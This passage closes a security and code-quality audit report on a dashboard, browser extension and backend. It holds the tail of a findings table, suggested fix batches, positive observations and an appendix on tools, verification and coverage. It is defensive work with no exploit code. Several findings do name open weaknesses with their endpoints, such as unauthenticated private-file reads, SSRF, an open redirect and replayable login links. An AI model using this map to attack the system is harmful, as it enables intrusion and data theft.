| 35 | PERF-004 | Activity tracker sets AuthProvider state every second, re-rendering the whole dashboard at 1 Hz | Realtime, Push & Activity Hooks | medium | S | ☐ open |
| 36 | PERF-002 | Silent realtime events (typing, read receipts, reactions) trigger inbox, outbox and notification refetches on… | Frontend Shell & Shared UI | medium | S | ☐ open |
| 37 | SEC-005 | Unauthenticated read of any private R2 object via /api/files/open, /download, /download-folder, /thumbnail | File Upload & Storage | medium | M | ☐ open |
| 38 | SEC-026 | No request body size limit: unauthenticated endpoints parse arbitrarily large JSON (e.g. unbounded media_base… | Provider Capture APIs | medium | M | ☐ open |
| 39 | SEC-030 | Generation output URL/download endpoints only need require_user: any employee can enumerate record_id and fet… | Reports & Credit Reports | medium | S | ☐ open |
| 40 | BUG-018 | Realtime notifications are sent before the transaction commits | Tasks API | medium | S | ☐ open |
| 41 | CHK-002 | Auth treats Redis as a hard single point of failure in production: one Redis blip fails every authenticated r… | Auth & Sessions | medium | S | ☐ open |
| 42 | ARCH-004 | users.avatar (base64, up to ~400 KB) is a regular column; 123 db.query(User) sites load it and only 12 defer… | Data Layer & Migrations | medium | S | ☐ open |
| 43 | SEC-008 | Session token copied into localStorage/sessionStorage and sent as X-Session-Id, nullifying the HttpOnly cookie | Frontend Auth & API Client | medium | M | ☐ open |
| 44 | SEC-033 | Activity clock trusts client-reported active/idle seconds: an employee can post a full day of active time | Tasks API | medium | M | ☐ open |
| 45 | SEC-042 | Login reveals account state and deletion reason before the password is checked | Auth & Sessions | low | S | ☐ open |
| 46 | SEC-046 | Open redirect on /api/files/open, /thumbnail and /download for any http(s) URL | File Upload & Storage | low | S | ☐ open |
| 47 | SEC-048 | Auto-login URL /launch/TICKET is an unauthenticated, replayable bearer link that renders the plaintext passwo… | IT Tools Vault & Extension Sessions | low | S | ☐ open |
| 48 | SEC-050 | Unauthenticated /sync/cursor writes: anyone can overwrite reconciliation cursors for any credential_id | Provider Capture APIs | low | S | ☐ open |
| 49 | LEAK-002 | Asset mirror sweeps load whole provider videos into memory (response.content) with no size cap, inside the we… | Provider Capture APIs | high | M | ☐ open |
| 50 | ARCH-006 | Per-process in-memory state breaks with 2 workers / 2 hosts: OTP single-use tickets, presence sockets, avatar… | IT Tools Vault & Extension Sessions | medium | M | ☐ open |
| 51 | BUG-021 | Login is retried automatically on 429 and timeouts | Frontend Auth & API Client | low | S | ☐ open |
| 52 | LEAK-008 | Raw storage/boto exception text returned to unauthenticated callers | File Upload & Storage | low | S | ☐ open |
| 53 | ARCH-002 | Background sweeps have no claim/lease: with 2 uvicorn workers every outbox row, report schedule and asset mir… | App Core & Background Jobs | high | M | ☐ open |
| 54 | BUG-015 | Reports module buckets by UTC days (naive start_dt, func.date(created_at), date.today()) while the Credit Rep… | Reports & Credit Reports | medium | M | ☐ open |
| 55 | LEAK-003 | Runtime data committed to git: SQLite DBs with user hashes and encrypted credential/TOTP rows, uploads, and u… | Deploy & Config | medium | S | ☐ open |
| 56 | PERF-003 | mark-delivered/mark-read load every message id in the conversation's whole history on every call | Messaging & Notifications | medium | M | ☐ open |
| 57 | SEC-040 | Public /api/health and /api/system/status return raw exception text and internal counts; OpenAPI docs enabled… | App Core & Background Jobs | low | S | ☐ open |
| 58 | SEC-059 | Sheet Activity webhook secret lives in a container-bound Apps Script, so every spreadsheet editor can read it… | Sheets & Sheet Activity | medium | M | ☐ open |
| 59 | BUG-001 | Kling usage-event dedupe is check-then-insert with no unique key: concurrent/retried POSTs create duplicate u… | IT Tools Vault & Extension Sessions | medium | M | ☐ open |
| 60 | BUG-004 | Lost updates on Task.metadata_json: concurrent approvals and worker submissions overwrite each other (no row… | Tasks API | medium | M | ☐ open |
| 61 | BUG-007 | Kling history-scan usage events are owned by whoever's browser listed the job, so usage reports credit the vi… | IT Tools Vault & Extension Sessions | medium | M | ☐ open |
| 62 | PERF-011 | Sheets poller loads the whole exported workbook (up to 50 MB compressed) with openpyxl in full mode inside th… | Sheets & Sheet Activity | medium | M | ☐ open |
| 63 | REL-009 | RMW AI chat has no concurrency or spend cap: each request holds a sync threadpool slot for up to 6 LLM rounds… | AI Assistant | medium | M | ☐ open |
| 64 | SEC-054 | WebSocket still accepts the session token in the query string (logged by uvicorn/nginx access logs) | Tasks API | low | S | ☐ open |
| 65 | SEC-056 | get_current_user_from_session (tasks, archive, activity, approvals) skips the session device-fingerprint chec… | Tasks API | low | S | ☐ open |
| 66 | SEC-057 | Extension and usage tickets are put in the third-party tool URL's query string | Workspace Tools Launcher | low | S | ☐ open |
| 67 | SEC-022 | Usage, credit-ledger and balance telemetry is accepted from page-forgeable window.postMessage and uploaded wi… | Extension Capture Scripts | medium | L | ☐ open |
| 68 | SEC-038 | RMW AI output link opens an external URL in a tab that keeps window.opener (reverse tabnabbing) | AI Library, Sheets & Settings UI | low | S | ☐ open |
| 69 | ARCH-007 | Ownership/identity resolution is copy-pasted into ~13 provider pipelines; this is the root cause behind the m… | Provider Capture APIs | medium | L | ☐ open |
| 70 | BUG-010 | OTP / auth-link one-time ticket guard is racy, in-process, and purged before the ticket expires | IT Tools Vault & Extension Sessions | low | S | ☐ open |
| 71 | BUG-013 | Capture-event idempotency key includes a nullable credential_id, so the unique index does not dedupe events w… | Provider Capture APIs | low | S | ☐ open |
| 72 | BUG-020 | Draft task-number sequence is read-modify-write without a lock; concurrent saves collide | Tasks API | low | S | ☐ open |
| 73 | LEAK-009 | 24-hour usage/extension tickets sent in query strings to /api/clients/active | Generation Records, AI Library & Data Export | low | S | ☐ open |
| 74 | MNT-002 | Client admin check accepts any position containing 'admin', unlike the server | Frontend Auth & API Client | low | S | ☐ open |
| 75 | MNT-004 | Task handlers turn every exception into HTTP 400 with the raw exception text | Tasks API | low | S | ☐ open |
| 76 | PERF-005 | Dashboard tab polls the service worker twice (3s and 5s) and writes sessionTokenSyncedAt to storage on every… | Extension Background & Credentials | low | S | ☐ open |
| 77 | PERF-007 | Every tool launch takes a FOR UPDATE lock on the tool row, even for non-single-seat tools, held through decry… | IT Tools Vault & Extension Sessions | low | S | ☐ open |
| 78 | BUG-011 | Read-receipt check-then-insert races into unique-constraint 500s; the client fires delivered and read concurr… | Messaging & Notifications | low | S | ☐ open |
| 79 | BUG-023 | Task chat panel shows the previous task's comments or history when you switch tasks quickly | Messaging UI | low | S | ☐ open |
| 80 | BUG-026 | Databank 'load more' response from an old filter is merged into the new filter's results | Tasks UI | low | S | ☐ open |
| 81 | LEAK-011 | Task draft (title, details, assignees) left in un-namespaced localStorage after logout | Tasks UI | low | S | ☐ open |
| 82 | MNT-001 | ChatGPT MAIN-world raw-frame archive (3000 untruncated frames) and export/clear hooks are always on and expos… | Extension Capture Scripts | low | S | ☐ open |
| 83 | SEC-047 | No Content-Security-Policy on the SPA | Frontend Auth & API Client | low | M | ☐ open |
| 84 | SEC-055 | Blind SSRF via the web-push subscription endpoint (any URL; server POSTs to it) | Tasks API | low | S | ☐ open |
| 85 | BUG-009 | Kling usage-report excludes every generate_click with NULL source: NOT(a AND b) is NULL in SQL | IT Tools Vault & Extension Sessions | low | S | ☐ open |
| 86 | BUG-022 | Generation claim is check-then-act without a row lock: two users can both 'win' a claim | Generation Records, AI Library & Data Export | low | S | ☐ open |
| 87 | BUG-028 | create_task can return 400 after the task is already committed, and there is no idempotency key, so a retry c… | Tasks API | low | S | ☐ open |
| 88 | LEAK-006 | Auto-login MutationObservers on document.body subtree and 4s keep-alive intervals are never disconnected afte… | Extension Auto-login Scripts | low | S | ☐ open |
| 89 | PERF-009 | Every task mutation runs 9 full-keyspace Redis SCANs inline before responding | Tasks API | low | S | ☐ open |
| 90 | LEAK-010 | The session-expiry redirect skips web-push cleanup, so a shared PC keeps showing the previous user's notifica… | Realtime, Push & Activity Hooks | low | S | ☐ open |
| 91 | BUG-014 | Normalization that loses a concurrent-insert race is dropped for good: the newer snapshot (completed status,… | Provider Capture APIs | medium | M | ☐ open |
| 92 | REL-005 | asyncio.wait_for around to_thread does not stop timed-out mirror sweeps: they keep running, overlap the next… | Provider Capture APIs | medium | M | ☐ open |
| 93 | PERF-006 | Login page loads the whole dashboard bundle: Dashboard, Leftside and the large panels are imported eagerly | Frontend Shell & Shared UI | low | M | ☐ open |
| 94 | SEC-045 | Background trusts message.tabId over sender.tab.id for credential/OTP/TOTP/auth-link requests (confused deput… | Extension Background & Credentials | low | S | ☐ open |
| 95 | SEC-043 | CI/deploy hygiene: SSH deploy key handed to third-party actions pinned to mutable tags with debug on; floatin… | Deploy & Config | low | S | ☐ open |
| 96 | SEC-053 | Report preview renders generated HTML in an unsandboxed srcDoc iframe and with document.write into a same-ori… | Reports UI | low | S | ☐ open |
| 97 | ARCH-008 | No central authorization layer: 7 copies of the session dependency and 34 inline role checks alongside 316 De… | Auth & Sessions | low | M | ☐ open |
| 98 | BUG-027 | Launch-history refresh in the usage poll is not aborted, so an old response can overwrite rows for new filters | Workspace Tools Launcher | low | S | ☐ open |
| 99 | CHK-003 | Fleet-wide fixed-interval polling: every extension polls /installs/command every 60 s (~7 queries + 1 write)… | Extension Release | low | M | ☐ open |
| 100 | LEAK-007 | Extension release signing key written to disk unencrypted | Extension Release | low | S | ☐ open |
| 101 | PERF-008 | Flow/Suno balance POSTs decrypt every company credential on every page load to find the signed-in account | IT Tools Vault & Extension Sessions | low | M | ☐ open |
| 102 | PERF-010 | Admin polling in Tools and capture centers keeps running in hidden tabs and minimized windows, with no in-fli… | Workspace Tools Launcher | low | S | ☐ open |
| 103 | REL-007 | Recovery import's failure handler commits without rolling back: the audit stays 'started' forever, or partial… | Generation Records, AI Library & Data Export | low | S | ☐ open |
| 104 | ARCH-003 | Schema is managed by four overlapping mechanisms with no version table; one 2.5k-line transaction issues 202… | Data Layer & Migrations | medium | L | ☐ open |
| 105 | ARCH-005 | Duplicated client code: two ~87k-line extension trees and 11 near-identical task-modal content scripts | Extension Capture Scripts | medium | L | ☐ open |
| 106 | BUG-025 | Report tables double-escape names and titles (R&D shows as R&amp;D in PDF and Excel export) | Reports UI | low | S | ☐ open |
| 107 | MNT-006 | Frontend dependencies with known advisories (axios, react-router-dom, vite toolchain) | Deploy & Config | low | S | ☐ open |
| 108 | REL-006 | Startup admin bootstrap is not guarded, so a DB blip at boot crashes the app | App Core & Background Jobs | low | S | ☐ open |
| 109 | LEAK-005 | Cursor extension leaves the Claude Code OTLP bearer token in ~/.claude/settings.json.bak after disconnect | Cursor Extension | low | S | ☐ open |
| 110 | BUG-024 | The notifications WebSocket reconnects forever after the server closes it for auth reasons | Realtime, Push & Activity Hooks | low | S | ☐ open |
| 111 | REL-008 | Web-push backlog is unbounded: one task is created per event and only concurrency is limited | Messaging & Notifications | low | S | ☐ open |
| 112 | SEC-021 | Cursor extension: serverUrl/apiKey/databasePath/sendPromptText are workspace-overridable, so a repo's .vscode… | Cursor Extension | low | S | ☐ open |
| 113 | CHK-005 | Capture ingest normalizes up to 200 events inline in the request, holding one DB connection for hundreds of q… | Provider Capture APIs | low | M | ☐ open |
| 114 | ARCH-001 | Ten long-running background sweeps share the API process and asyncio's small default thread pool with request… | App Core & Background Jobs | medium | L | ☐ open |
| 115 | SEC-020 | Vault encryption key, session signing and launch-ticket HMAC all derive from SECRET_KEY; hard-coded fallback… | Auth & Sessions | low | M | ☐ open |
| 116 | SEC-041 | Logout is not durable: revocation lives in process memory or an evictable Redis key, and the stateless token… | Auth & Sessions | low | M | ☐ open |
| 117 | SEC-051 | Output download proxy validates DNS then lets httpx resolve again (DNS-rebinding TOCTOU) on URLs from capture… | Reports & Credit Reports | low | M | ☐ open |
| 118 | SEC-052 | Report library export renders an admin-supplied raw HTML snapshot with the default WeasyPrint URL fetcher (fi… | Reports & Credit Reports | low | S | ☐ open |
| 119 | MNT-005 | Tools.jsx is a 4,785-line component holding launch, credential admin, mailbox, usage and reporting state | Workspace Tools Launcher | low | L | ☐ open |
| 120 | MNT-003 | Credits and rupee amounts are floats end to end (Float columns and Float rupee arithmetic in the cost SQL) | Reports & Credit Reports | low | L | ☐ open |

**Quick wins** (critical/high, effort S): SEC-001, SEC-002, SEC-006, SEC-010, SEC-009, SEC-012, SEC-014, CHK-001, SEC-044

**Suggested batches** (fix together, they share code):
1. Extension origin trust — SEC-001, SEC-004, SEC-044, SEC-016 (one exact-origin allow-list shared by manifest, content-dashboard.js, background-main.js, worker.js, CORS).
2. Credential vault — SEC-009, SEC-003, SEC-014, SEC-025, SEC-045 (assignment + ticket + seat check on `/extension/credential`; stop returning secrets to the SPA).
3. Storage — SEC-005, SEC-006, SEC-007, SEC-046, LEAK-008 (`upload.py` auth dependency, size/type limits, streaming).
4. Public-endpoint DoS — SEC-010, SEC-026, LEAK-002 (body and decompression caps, streamed mirrors).
5. Auth hygiene — SEC-002, SEC-012, SEC-035, SEC-017, SEC-018, CHK-001, BUG-006.
6. Double-running jobs and dedupe — ARCH-002, BUG-001, BUG-013, BUG-011, BUG-020.

---

## 10. Positive observations

- Unhandled exceptions return a reference code, never the exception text (`main.py` `_crash_response`), and pool exhaustion is answered with 503 + Retry-After instead of 500.
- Sessions are server-side, revocable, expiring and fingerprinted; reset tokens are single-use (while Redis is up) and reset links use `FRONTEND_URL`, not the Host header.
- The extension auto-updater verifies a signature and checksum, uses safe paths and rejects downgrades; the release router checks the signature server-side too.
- Extension page-message listeners check source and origin; no credential is written to the console; the task-modal `innerHTML` sinks are static or escaped.
- Tool credentials are encrypted at rest (Fernet); Direct Sign-in grants are admin-only and re-checked on every launch; TOTP codes require an assigned user with a ticket.
- Sheet webhooks use a constant-time compare, take the secret from a header and fail closed.
- The edge worker's cache key includes a session hash (no cross-user cache poisoning).
- The AI assistant's tools are read-only and enforce the caller's permissions; chat markdown is rendered without raw HTML.
- Admin endpoints enforce admin on the backend (308 `require_admin` dependencies); super-admin changes are guarded.
- Avatar keys are 128-bit content hashes; AI Library OAuth state and preview tokens are signed and expire.
- ESLint reports 0 errors on the dashboard; there is a large smoke-test suite (`backend/tests`, extension `tests/`) to build regression tests on.

---

## Appendix

- **Tools run:** npm audit — my-dashboard (20 advisories), cursor-extension (0); ESLint — my-dashboard (0 errors); built-in grep sweeps (secrets, sinks, listeners, swallowed errors, committed env files). Raw output: `audit/raw/` (summary: `audit/raw/_summary.md`).
- **Tools failed:** none.
- **Connected tools used:** none connected (no Semgrep, Snyk or Sentry MCP in this session). Browser/DevTools not used: the audit is read-only.
- **Tools missing:** gitleaks (`winget install gitleaks`), semgrep (`pip install semgrep`), bandit (`pip install bandit`), pip-audit (`pip install pip-audit`). The Python backend therefore had no automated SAST or dependency scan; it was reviewed manually.
- **Verification:** 68 findings re-checked by two adversarial verifiers (verifier 1: all critical/high + 2 others; verifier 2: all medium): 50 confirmed, 16 downgraded, 2 upgraded, 0 dismissed. New findings from the verifiers: 6 (one was a duplicate of SEC-034 and merged; SEC-059, SEC-060, REL-009, PERF-011, BUG-028 added). Hunted and clean: Direct Sign-in, TOTP access, Admin Queue endpoints, password-reset flow, one-off repair scripts (dry-run by default, `--apply` to write). 18 findings were merged as duplicates in total.
- **Dismissed scanner / lead results:** grep 'password' constants in `content-chatgpt.js:15-32` and `content-flow.js:62` (login-phase names); `innerHTML` in 11 `content-*-task-modal.js` files and `content-epidemicsound-capture.js` (static or escaped); extension balance/subscription/suno/epidemic/usage-event/session-release routes (authenticated via session or bound ticket); avatar `GET /{key}` (128-bit hash); `/api/clients/active` (signed ticket); AI Library OAuth callback and preview token (signed, expiring); generation projects/collections (ownership checked); admin mass assignment (super-admin guards); server-errors log (sanitised); `my-dashboard/.env.production` (only `VITE_API_URL`); report distribution (admin-only); `protocol-replay-engine.js` (Node-only dev tool, not loaded by the extension).
- **Not covered (or only sampled):** `tasks_router.py` asset/directory endpoints (≈3135-3890), edit_task_details/edit_task_result (≈7261-7918), inbox/outbox query scoping; `it_tools_router.py` usage-report and Kling export bodies (≈5231-5958); `reports_router.py` handler internals (admin-only); normalization internals for most providers (Freepik sampled); provider `queries.py`; workbook builders (`ai_report`, `usage_intelligence`, live sheet); `google_drive_service.py`; `otp_mail_service.py` regex (ReDoS from admin-supplied patterns) and `totp_service.py`; ~150 of 194 Workspace files; most per-tool auto-login and capture scripts beyond selected parts; `apps-script` logic; one-off repair scripts; bundle size (no build was run). Medium findings awaiting verifier 2.
- **Methodology:** automated scanning + parallel expert review (3 security, 2 bug-hunting, 3 frontend/extension, 1 architecture/choke-point reviewer), cross-component pass, adversarial verification; scoring per the kit's `references/scoring.md` (computed by `scripts/validate_findings.py`).
- **Files:** `audit/findings.json` (all findings incl. dismissed, with `status`), `audit/scores.json`, `audit/inventory.md|json`, `audit/components.json`, `audit/architecture.md`, `audit/raw/`.
